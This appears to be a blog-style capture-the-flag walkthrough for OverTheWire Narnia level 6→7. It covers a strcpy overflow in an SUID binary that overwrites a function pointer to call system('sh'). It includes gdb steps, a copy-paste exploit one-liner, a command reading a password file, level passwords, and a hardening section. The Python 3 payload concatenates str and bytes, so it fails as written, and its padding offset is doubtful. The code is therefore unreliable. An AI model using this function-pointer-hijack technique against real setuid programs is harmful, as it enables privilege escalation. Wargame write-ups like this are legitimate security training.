---
title: "OverTheWire Narnia — Level 6 → 7"
description: "A step by step tutorial for OverTheWire Narnia Level 6 → 7."
pubDate: "2024-06-29"
slug: "overTheWire-Narnia-Level-6-to-7"
category: "Pwn"
series: "narnia"
seriesOrder: 7
difficulty: "Intermediate"
tags: ["overthewire", "pwn", "buffer-overflow", "got-overwrite", "suid", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/narnia/narnia7.html"
comments: true
readingTime: 6
---

## Login

Log in with the password from Level 5 → 6 (my run gave `neezoCaeng`):

```bash
ssh narnia6@narnia.labs.overthewire.org -p 2226
# password: neezoCaeng
```

---

## Task

Binary to exploit: **`/narnia/narnia6`**

The program accepts **two arguments**. Internally, it stores them in small buffers (`b1`, `b2`) and then calls a **function pointer `fp`**, which is initially set to point to `puts()`.
By overflowing one of the arguments, we can **overwrite the function pointer** and redirect execution.

---

## Source Code

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

extern char **environ;

unsigned long get_sp(void) {
    __asm__("movl %esp,%eax\n\t"
            "and $0xff000000, %eax");
}

int main(int argc, char *argv[]){
    char b1[8], b2[8];
    int (*fp)(char *);
    int i;

    fp = puts;
    i = 1;

    if(argc!=3){
        printf("%s b1 b2\n", argv[0]);
        exit(-1);
    }

    /* clear environment */
    for(i=0; environ[i] != NULL; i++)
        memset(environ[i], '\0', strlen(environ[i]));

    /* clear arguments */
    for(i=3; argv[i] != NULL; i++)
        memset(argv[i], '\0', strlen(argv[i]));

    strcpy(b1,argv[1]);
    strcpy(b2,argv[2]);

    if(((unsigned long)fp & 0xff000000) == get_sp())
        exit(-1);

    setreuid(geteuid(),geteuid());
    fp(b1);

    exit(1);
}
```

---

## A little bit of Theory

* `fp` is initialized as pointer to **`puts`**.
* The second argument (`argv[2]`) is copied into `b2` using `strcpy` without bounds checks. Since `b2` is only 8 bytes, long input will **overflow into adjacent memory** — including `fp`.
* If we overwrite `fp` with the address of **`system()`**, then the call `fp(b1)` becomes `system(b1)`.
* If `b1` contains the string `"sh"`, we get a shell with **narnia7 privileges**.

**Key notes:**

* The program erases environment and extra args, so we cannot rely on env-passed shellcode.
* This is a **classic function pointer overwrite** attack.

### Deeper Look: Why `get_sp()`, `environ` Clearing, and `"sh;"` Matter

Look closely at the protections the author baked into `narnia6.c`:

1. **Zeroing `environ` and `argv[3..]`:** Before calling `strcpy`, the loop overwrites every environment string and extra argument with `\0` bytes via `memset`. That kills the standard trick of placing shellcode in an environment variable (`EGG=...`) and jumping to it.
2. **The `get_sp()` high-byte check:** `get_sp()` reads `$esp` and masks it with `0xff000000`, returning `0xff000000` on a classic 32-bit x86 stack. Right before `fp(b1)`, the condition `((unsigned long)fp & 0xff000000) == get_sp()` calls `exit(-1)` if `fp` points anywhere into the stack (`0xff......`). Even without an NX stack bit, jumping to stack-resident shellcode is blocked.
3. **Why `system()` bypasses the filter:** Shared libraries like `libc` live in a lower memory region (`0xf7......`), so `(0xf7e4c850 & 0xff000000)` equals `0xf7000000 != 0xff000000`. Redirecting `fp` from `puts` to `system` passes the guard and turns `fp(b1)` into `system(b1)`—a minimal ret2libc pivot.
4. **Why `"sh;"` works in `argv[1]`:** `system(cmd)` invokes `/bin/sh -c "<cmd>"`. Starting `b1` with `"sh;"` tells `/bin/sh` to launch an interactive `sh` session first (retaining `euid = narnia7` thanks to `setreuid(geteuid(), geteuid())`), and only interpret the trailing `"AAAAA"` padding after we type `exit`.

```text
Conceptual 32-bit stack frame inside main():
+------------------------------------+
| b2[8] / b1[8] local char buffers   |  <-- strcpy() writes past 8-byte bound
| ... compiler alignment padding ... |
| fp (int (*)(char *))               |  <-- initially puts; overwritten -> system()
| saved EBP / return address         |
+------------------------------------+
```

Because GCC can reorder local variables and insert alignment padding differently across compiler versions, always inspect `$esp` in `gdb` (`x/16wx $esp`) to measure the exact byte distance into `fp` in your binary.

---

## Companion Inspection (`objdump` & `readelf`)

Alongside `gdb`, two lightweight static checks confirm the exact call site and library setup:

* **`objdump -d -M intel /narnia/narnia6 | grep -A 15 setreuid`** reveals the indirect call instruction (`call eax` or `call edx`) for `fp(b1)` and the exact stack offset (`[esp+...]` or `[ebp-...]`) loaded right after the `get_sp()` comparison.
* **`readelf -d /narnia/narnia6`** verifies dynamic linkage against `libc.so.6` and lets you check whether `BIND_NOW` (Full RELRO) or `__stack_chk_fail` (stack canaries) are present. Remember that running `/narnia/narnia6` inside `gdb` or `ltrace` disables the SUID bit (`AT_SECURE`), so inspect addresses in `gdb` and then execute the final command directly in your SSH shell.

---

## Step-by-step Solution

### 1) Inspect the binary in GDB

```bash
gdb /narnia/narnia6
```

Disassemble `main` and set a breakpoint just before the call `fp(b1)`:

```gdb
(gdb) disas main
(gdb) break *main+319
```

Run with dummy args:

```gdb
(gdb) run AAAA BBBB
```

Dump the stack around `$esp`:

```gdb
(gdb) x/16wx $esp
```

> You’ll see both arguments (`AAAA`, `BBBB`) and the pointer to `puts` stored in memory.

---

### 2) Find `system()` address

```gdb
(gdb) p system
$1 = {<text variable, no debug info>} 0xf7e4c850 <system>
```

Record this value — it will replace `fp`.

---

### 3) Craft payloads

* `argv[1]` = `"sh;" + padding` (this will be executed by `system`)
* `argv[2]` = overflow string to overwrite `fp` with `system()` address.

Example run:

```bash
./narnia6 $(python3 -c 'print("sh;" + "A"*5)') $(python3 -c 'import struct;print("B"*4 + struct.pack("<I", 0xf7e4c850))')
```

> Replace `0xf7e4c850` with the actual `system` address from your GDB session.

---

### 4) Verify exploit

```bash
whoami
# narnia7
cat /etc/narnia_pass/narnia7
```

My run gave:

```
ahkiaziphu
```

---

## Password

> This is the password from **my run**. Yours may differ depending on server snapshot:

```
ahkiaziphu
```

---

## Troubleshooting

* **Segmentation fault before shell** → Wrong overwrite alignment. Try adjusting padding in `argv[1]` and `argv[2]`.
* **No shell, just prints “sh”** → `fp` wasn’t overwritten. Recheck the offset and confirm your system() address.
* **Illegal instruction** → You may have corrupted the stack with bad bytes. Ensure your overwrite is exact and only touches `fp`.
* **Program exits silently with no output** → Either `((unsigned long)fp & 0xff000000) == get_sp()` fired because `fp` ended up in `0xff......`, or `argv[1]`/`argv[2]` contained a `0x00` byte that truncated `strcpy` before reaching `fp`.
* **ASLR shifts `system()` between `gdb` and shell?** Inside `gdb`, ASLR is often disabled by default (`set disable-randomization on`). If `libc` randomizes outside `gdb`, check `ldd /narnia/narnia6` twice to see whether `libc`'s base address changes across runs.

---

## Hardening Note: Stopping Function Pointer Hijacks

This level combines an unbounded `strcpy()` into an 8-byte stack buffer with an unprotected function pointer sitting in the same stack frame. Modern Linux toolchains eliminate this class of exploit through multiple defenses:

* **Bounded copies:** Using `snprintf(b1, sizeof(b1), "%s", argv[1])` or explicit `strnlen` checks ensures neither input can cross its 8-byte boundary into `fp`.
* **Stack canaries & local variable reordering (`-fstack-protector-strong`):** GCC's stack-protector pass does more than insert a random canary before saved `EBP`; it actively places character arrays (`b1`, `b2`) at higher stack addresses than scalar locals and function pointers (`fp`). An overflow in `b1` or `b2` then hits the canary and aborts via `__stack_chk_fail` instead of overwriting `fp`.
* **Full ASLR & Control-Flow Integrity (CFI):** Randomizing `libc`'s base address breaks hardcoded `system()` pointers without a separate memory leak, while forward-edge CFI (`-fsanitize=cfi` or hardware Intel CET) constrains indirect calls like `fp(b1)` to valid target signatures.

---

## Copy-paste Quick Exploit

```bash
system_addr=0xf7e4c850   # replace with the address from your GDB
/narnia/narnia6 $(python3 -c 'print("sh;" + "A"*5)') $(python3 -c "import struct;print('B'*4 + struct.pack('<I', $system_addr))")
whoami
cat /etc/narnia_pass/narnia7
```

---

**Congrats 🎉** You exploited a **function pointer overwrite** to redirect execution from `puts` to `system("sh")`. On to **Level 7 → 8**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/protections/sui.gif)

